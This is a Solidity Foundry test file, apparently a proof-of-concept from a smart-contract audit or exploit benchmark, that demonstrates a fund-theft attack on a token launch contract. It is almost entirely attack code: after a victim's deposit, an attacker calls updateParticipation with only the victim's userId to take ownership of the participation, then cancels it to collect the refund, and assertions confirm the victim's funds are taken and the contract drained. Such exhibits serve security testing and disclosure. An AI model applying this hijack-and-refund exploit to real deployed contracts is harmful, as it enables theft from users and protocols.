// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_14_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        address attacker = address(0xBAD);
        _attacker(attacker);
        _victim(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        // 1. Victim participates normally (1000 tokens / 1000 currency)
        ParticipationRequest memory pr = _createParticipationRequest();
        bytes memory psig = _signRequest(abi.encode(pr));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000 * 10 ** 18);
        launch.participate(pr, psig);
        vm.stopPrank();

        uint256 attackerBefore = currency.balanceOf(attacker);
        uint256 victimBefore = currency.balanceOf(user1);

        // 2. Attacker hijacks the victim's participation via updateParticipation:
        // only userId must match prevInfo; userAddress (executor) is attacker,
        // and newInfo.userAddress is overwritten to msg.sender.
        UpdateParticipationRequest memory ur = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: "attackerNewPartId0000000000000",
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory usig = _signRequest(abi.encode(ur));

        vm.startPrank(attacker);
        launch.updateParticipation(ur, usig);

        // 3. Attacker cancels the (now attacker-owned) participation -> refund to attacker
        CancelParticipationRequest memory cr = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: ur.newLaunchParticipationId,
            userId: testUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory csig = _signRequest(abi.encode(cr));
        launch.cancelParticipation(cr, csig);
        vm.stopPrank();

        uint256 stolen = currency.balanceOf(attacker) - attackerBefore;
        assertTrue(stolen >= 1000 * 10 ** 18, "no funds extracted");
        assertEq(currency.balanceOf(user1), victimBefore, "victim unexpectedly refunded");
        assertEq(currency.balanceOf(address(launch)), 0, "protocol drained");
    }
}
